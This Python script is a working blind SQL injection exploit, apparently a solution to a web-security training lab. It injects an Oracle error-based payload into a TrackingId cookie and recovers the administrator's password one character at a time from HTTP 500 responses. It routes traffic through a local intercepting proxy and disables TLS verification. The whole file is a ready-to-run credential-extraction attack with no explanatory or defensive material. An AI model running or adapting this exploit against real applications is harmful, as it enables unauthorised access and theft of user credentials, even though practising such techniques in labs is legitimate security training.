import requests
import sys
import urllib3
import urllib
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def blind_sqli_conditional_errors(s,url):
	password=""
	for i in range(1,21):
		for j in range(32,127):
			payload=f"' || (select CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users where username='administrator' and ascii(substr(password,{i},1))='{j}') || '"
			payload_enc=urllib.parse.quote(payload)
			cookies={'TrackingId':'E9npiBw5yE6C5jiR'+payload_enc,'session':'cUCNgx52sIS2SvXTLDq581AemSEYhJrS'}
			r=s.get(url,cookies=cookies,verify=False,proxies=proxies)
			res=r.text
			if "500" in str(r.status_code):
				password+=chr(j)
				sys.stdout.write('\r'+password)
				sys.stdout.flush()
				break
			else:
				sys.stdout.write('\r'+password+chr(j))
				sys.stdout.flush()
	return password
def main():
	if len(sys.argv) != 2:
		print(f"Usage: python3 {sys.argv[0]} <target_url>")
		print(f"Example: python3 {sys.argv[0]} http://example.com/vulnerable_endpoint")
		sys.exit(1)
	url = sys.argv[1].rstrip("/")
	s=requests.Session()
	password=blind_sqli_conditional_errors(s,url)
	if password:
		print("[+] The password is ",password)
	else:
		print("[+] Exploit failed.")
if __name__ == "__main__":
	main()
